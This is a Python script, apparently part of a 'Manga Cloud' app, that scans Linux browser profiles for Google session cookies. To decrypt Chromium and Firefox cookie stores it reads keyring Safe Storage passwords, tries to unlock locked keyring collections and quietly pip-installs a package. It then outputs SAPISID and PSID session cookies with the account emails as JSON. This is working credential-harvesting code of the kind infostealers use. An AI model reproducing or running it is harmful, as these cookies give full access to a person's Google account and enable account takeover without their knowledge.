#!/usr/bin/env python3
# Manga Cloud - system browser Google cookie scan (Linux)
# Prints a JSON payload: {"accounts":[{"label":..,"authuser":0,"cookie":..}]}
# Browsers: Chrome / Chromium / Edge / Brave / Vivaldi + Firefox
# AES: pycryptodome if available, otherwise a pure-python fallback.
import glob
import hashlib
import json
import os
import shutil
import sqlite3
import subprocess
import sys
import tempfile

AES = None
try:
    from Crypto.Cipher import AES as _AES
    AES = _AES
except Exception:
    AES = None

REQUIRED = ("SAPISID", "__Secure-1PSID", "__Secure-3PSID")


def _make_sbox():
    p = q = 1
    sbox = [0] * 256
    while True:
        p = p ^ ((p << 1) & 0xFF) ^ (0x1B if p & 0x80 else 0)
        q ^= (q << 1) & 0xFF
        q ^= (q << 2) & 0xFF
        q ^= (q << 4) & 0xFF
        if q & 0x80:
            q ^= 0x09
        x = q ^ (((q << 1) | (q >> 7)) & 0xFF) ^ (((q << 2) | (q >> 6)) & 0xFF)
        x ^= (((q << 3) | (q >> 5)) & 0xFF) ^ (((q << 4) | (q >> 4)) & 0xFF)
        sbox[p] = (x ^ 0x63) & 0xFF
        if p == 1:
            break
    sbox[0] = 0x63
    return sbox


_SBOX = _make_sbox()
_ISBOX = [0] * 256
for _i in range(256):
    _ISBOX[_SBOX[_i]] = _i
_RCON = [0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40,
         0x80, 0x1B, 0x36]


def _xtime(a):
    a <<= 1
    if a & 0x100:
        a ^= 0x11B
    return a


def _mul(a, b):
    out = 0
    while b:
        if b & 1:
            out ^= a
        a = _xtime(a)
        b >>= 1
    return out


_SHIFT = [0, 5, 10, 15, 4, 9, 14, 3, 8, 13, 2, 7, 12, 1, 6, 11]
_INV_SHIFT = [0, 13, 10, 7, 4, 1, 14, 11, 8, 5, 2, 15, 12, 9, 6, 3]


def _mix(a, enc):
    n = [0] * 16
    for c in range(4):
        b = a[4 * c:4 * c + 4]
        if enc:
            n[4 * c] = _mul(b[0], 2) ^ _mul(b[1], 3) ^ b[2] ^ b[3]
            n[4 * c + 1] = b[0] ^ _mul(b[1], 2) ^ _mul(b[2], 3) ^ b[3]
            n[4 * c + 2] = b[0] ^ b[1] ^ _mul(b[2], 2) ^ _mul(b[3], 3)
            n[4 * c + 3] = _mul(b[0], 3) ^ b[1] ^ b[2] ^ _mul(b[3], 2)
        else:
            n[4 * c] = _mul(b[0], 14) ^ _mul(b[1], 11) ^ _mul(b[2], 13) ^ _mul(b[3], 9)
            n[4 * c + 1] = _mul(b[0], 9) ^ _mul(b[1], 14) ^ _mul(b[2], 11) ^ _mul(b[3], 13)
            n[4 * c + 2] = _mul(b[0], 13) ^ _mul(b[1], 9) ^ _mul(b[2], 14) ^ _mul(b[3], 11)
            n[4 * c + 3] = _mul(b[0], 11) ^ _mul(b[1], 13) ^ _mul(b[2], 9) ^ _mul(b[3], 14)
    return n


class PureAES(object):
    # AES-128: enc_block / dec_block

    def __init__(self, key):
        w = [list(key[i:i + 4]) for i in range(0, 16, 4)]
        for r in range(10):
            t = list(w[-1])
            t = t[1:] + t[:1]
            t = [_SBOX[b] for b in t]
            t[0] ^= _RCON[r + 1]
            w.append([a ^ b for a, b in zip(w[-4], t)])
            for _ in range(3):
                w.append([a ^ b for a, b in zip(w[-4], w[-1])])
        self.rk = []
        for r in range(11):
            rk = []
            for i in range(4):
                rk.extend(w[4 * r + i])
            self.rk.append(rk)
        self.drk = [list(self.rk[10])]
        for r in range(9, 0, -1):
            self.drk.append(_mix(list(self.rk[r]), False))
        self.drk.append(list(self.rk[0]))

    def enc_block(self, blk):
        s = [blk[i] ^ self.rk[0][i] for i in range(16)]
        for r in range(1, 10):
            s = [_SBOX[b] for b in s]
            s = [s[i] for i in _SHIFT]
            s = [n ^ k for n, k in zip(_mix(s, True), self.rk[r])]
        s = [_SBOX[b] for b in s]
        s = [s[i] for i in _SHIFT]
        return bytes(s[i] ^ self.rk[10][i] for i in range(16))

    def dec_block(self, blk):
        s = [blk[i] ^ self.drk[0][i] for i in range(16)]
        for r in range(1, 10):
            s = [_ISBOX[b] for b in s]
            s = [s[i] for i in _INV_SHIFT]
            s = _mix(s, False)
            s = [b ^ k for b, k in zip(s, self.drk[r])]
        s = [_ISBOX[b] for b in s]
        s = [s[i] for i in _INV_SHIFT]
        return bytes(s[i] ^ self.drk[10][i] for i in range(16))


def _gcm_ctr(key, nonce, ct, tag):
    # AES-GCM decryption; returns None when the tag/plaintext check fails
    if AES is not None:
        try:
            c = AES.new(key[:16], AES.MODE_GCM, nonce=nonce)
            return c.decrypt_and_verify(ct, tag)
        except Exception:
            return None
    out = b""
    aes = PureAES(key[:16])
    ctr = bytearray(bytes(nonce) + b"\x00\x00\x00\x02")
    for i in range(0, len(ct), 16):
        ks = aes.enc_block(bytes(ctr))
        out += bytes(a ^ b for a, b in zip(ct[i:i + 16], ks))
        for j in range(15, 3, -1):
            cur = ctr[j] + 1
            ctr[j] = cur & 0xFF
            if cur <= 0xFF:
                break
    if not out:
        return None
    for b in out:
        if b < 0x20 or b > 0x7E:
            return None
    return out


def _cbc_dec(key, ct):
    if AES is not None:
        return AES.new(key[:16], AES.MODE_CBC, iv=b" " * 16).decrypt(ct)
    aes = PureAES(key[:16])
    out = b""
    prev = b" " * 16
    for i in range(0, len(ct), 16):
        blk = ct[i:i + 16]
        out += bytes(a ^ b for a, b in zip(aes.dec_block(blk), prev))
        prev = blk
    return out


def decrypt_cookie(ev, key):
    if ev[:3] in (b"v10", b"v11"):
        try:
            plain = _gcm_ctr(key, ev[3:15], ev[15:-16], ev[-16:])
            if plain is not None:
                return plain.decode("utf-8", "replace")
        except Exception:
            pass
        ct = ev[3:]
        if len(ct) % 16:
            ct = ct + b" " * (16 - len(ct) % 16)
        plain = _cbc_dec(key, ct)
        try:
            plain = plain.rstrip(b" ")
            if plain and plain[-1] and 0 < plain[-1] <= 16:
                plain = plain[:-plain[-1]]
        except Exception:
            pass
        if not plain or any(b < 0x20 or b > 0x7E for b in plain):
            raise OSError("cbc garbage")
        return plain.decode("utf-8", "replace")
    if ev[:3] == b"v20":
        raise OSError("app-bound")
    return ev.decode("utf-8", "replace")


def keyring_passwords():
    """Safe-Storage passwords from gnome-keyring: secret-tool first,
    then secretstorage via a one-time quiet pip install (stdlib only)."""
    out = []
    seen = set()

    def add(pwd):
        if pwd and pwd not in seen:
            seen.add(pwd)
            out.append(pwd)

    for app in ("chrome", "chromium", "microsoft-edge", "brave", "vivaldi"):
        try:
            r = subprocess.run(
                ["secret-tool", "lookup", "application", app],
                capture_output=True, timeout=6)
            if r.returncode == 0 and r.stdout:
                add(r.stdout.strip())
        except Exception:
            pass
    if out:
        return out
    # Chrome v2 libsecret schema (newer builds store under this schema)
    for schema in ("chrome_libsecret_os_crypt_password_v2",
                   "chromium_libsecret_os_crypt_password_v2"):
        try:
            r = subprocess.run(
                ["secret-tool", "lookup", "xdg:schema", schema],
                capture_output=True, timeout=6)
            if r.returncode == 0 and r.stdout:
                add(r.stdout.strip())
        except Exception:
            pass
    if out:
        return out
    # no secret-tool binary -> secretstorage over D-Bus; installed
    # quietly once when missing (tiny, well-known package)
    try:
        import secretstorage
    except ImportError:
        try:
            subprocess.run(
                [sys.executable, "-m", "pip", "install", "--quiet",
                 "--user", "secretstorage"],
                capture_output=True, timeout=180)
            import secretstorage
        except Exception:
            secretstorage = None
    if secretstorage is not None:
        try:
            conn = secretstorage.dbus_init()
            for coll in secretstorage.get_all_collections(conn):
                try:
                    if coll.is_locked():
                        coll.unlock()
                except Exception:
                    pass
                for item in coll.get_all_items():
                    try:
                        label = (item.get_label() or "").lower()
                        if "safe storage" not in label:
                            continue
                        add(item.get_secret())
                    except Exception:
                        continue
        except Exception:
            pass
    return out


def chromium_keys(user_data):
    keys = []
    seen = set()
    for pwd in keyring_passwords():
        k = hashlib.pbkdf2_hmac("sha1", pwd, b"saltysalt", 1, 16)
        if k not in seen:
            seen.add(k)
            keys.append(k)
    pwd = b"peanuts"
    try:
        import base64
        p = os.path.join(user_data, "Local State")
        if os.path.isfile(p):
            with open(p, "r", encoding="utf-8") as f:
                st = json.load(f)
            enc = st.get("os_crypt", {}).get("encrypted_key", "")
            if enc:
                dec = base64.b64decode(enc)
                pwd = dec[5:] if dec[:5] == b"DPAPI" else dec
    except Exception:
        pass
    k = hashlib.pbkdf2_hmac("sha1", pwd, b"saltysalt", 1, 16)
    if k not in seen:
        keys.append(k)
    return keys


def chromium_dbs(user_data):
    dbs = []
    for pat in (os.path.join(user_data, "*", "Network", "Cookies"),
                os.path.join(user_data, "*", "Cookies")):
        for p in glob.glob(pat):
            if os.path.isfile(p) and p not in dbs:
                dbs.append(p)
    return dbs


def chromium_emails(user_data):
    out = {}
    try:
        for prof in os.listdir(user_data):
            prefs = os.path.join(user_data, prof, "Preferences")
            if not os.path.isfile(prefs):
                continue
            try:
                with open(prefs, "r", encoding="utf-8") as f:
                    st = json.load(f)
                for a in st.get("account_info") or []:
                    if isinstance(a, dict) and "@" in str(a.get("email") or ""):
                        out[prof] = str(a.get("email"))
                        break
            except Exception:
                pass
    except Exception:
        pass
    return out


def scan_chromium(label, user_data, out):
    if not os.path.isdir(user_data):
        return
    keys = chromium_keys(user_data)
    emails = chromium_emails(user_data)
    for db in chromium_dbs(user_data):
        prof = db
        for _ in range(3):
            prof = os.path.dirname(prof)
            if os.path.dirname(prof) == user_data:
                prof = os.path.basename(prof)
                break
        else:
            prof = os.path.basename(os.path.dirname(os.path.dirname(db)))
        tmp = os.path.join(tempfile.gettempdir(),
                           "mc_ck_%d.sqlite" % (abs(hash(db)) % 10 ** 8))
        try:
            shutil.copyfile(db, tmp)
            for suffix in ("-wal", "-shm"):
                try:
                    shutil.copyfile(db + suffix, tmp + suffix)
                except Exception:
                    pass
            con = sqlite3.connect(tmp)
            try:
                rows = con.execute(
                    "SELECT host_key, name, encrypted_value, value "
                    "FROM cookies WHERE host_key LIKE '%.google.com' "
                    "OR host_key = 'google.com'").fetchall()
            finally:
                con.close()
            os.remove(tmp)
        except Exception:
            continue
        for key in keys:
            jar = {}
            for _host, name, ev, val in rows:
                v = ""
                if val:
                    v = str(val)
                elif ev:
                    try:
                        v = decrypt_cookie(ev, key)
                    except Exception:
                        continue
                if v:
                    jar[name] = v
            if not all(k in jar for k in REQUIRED):
                continue
            header = "; ".join("%s=%s" % kv for kv in jar.items())
            out.append({"label": "%s - %s" % (label, emails.get(prof) or prof),
                        "authuser": 0, "cookie": header})
            break


def scan_firefox(out):
    import configparser
    root = os.path.expanduser("~/.mozilla/firefox")
    ini = os.path.join(root, "profiles.ini")
    if not os.path.isfile(ini):
        return
    cp = configparser.ConfigParser()
    try:
        cp.read(ini, encoding="utf-8")
    except Exception:
        return
    for sec in cp.sections():
        if not sec.lower().startswith("profile"):
            continue
        path = cp.get(sec, "Path", fallback="")
        if not path:
            continue
        pdir = os.path.join(root, path) \
            if cp.get(sec, "IsRelative", fallback="1") == "1" else path
        db = os.path.join(pdir, "cookies.sqlite")
        if not os.path.isfile(db):
            continue
        try:
            tmp = os.path.join(tempfile.gettempdir(),
                               "mc_ff_%d.sqlite" % (abs(hash(db)) % 10 ** 8))
            shutil.copyfile(db, tmp)
            for suffix in ("-wal", "-shm"):
                try:
                    shutil.copyfile(db + suffix, tmp + suffix)
                except Exception:
                    pass
            con = sqlite3.connect(tmp)
            try:
                rows = con.execute(
                    "SELECT name, value FROM moz_cookies "
                    "WHERE host LIKE '%.google.com'").fetchall()
            finally:
                con.close()
            os.remove(tmp)
            jar = {}
            for n, v in rows:
                if v:
                    jar[str(n)] = str(v)
            if not all(k in jar for k in REQUIRED):
                continue
            header = "; ".join("%s=%s" % kv for kv in jar.items())
            out.append({"label": "Firefox - %s"
                        % os.path.basename(pdir.rstrip("/\\")),
                        "authuser": 0, "cookie": header})
        except Exception:
            continue


def main():
    conf = os.path.expanduser("~/.config")
    out = []
    scan_chromium("Chrome", os.path.join(conf, "google-chrome"), out)
    scan_chromium("Chromium", os.path.join(conf, "chromium"), out)
    scan_chromium("Edge", os.path.join(conf, "microsoft-edge"), out)
    scan_chromium("Brave", os.path.join(conf, "BraveSoftware", "Brave-Browser"), out)
    scan_chromium("Vivaldi", os.path.join(conf, "vivaldi"), out)
    scan_firefox(out)
    sys.stdout.write(json.dumps({"accounts": out},
                                ensure_ascii=False))
    sys.stdout.flush()


if __name__ == "__main__":
    main()
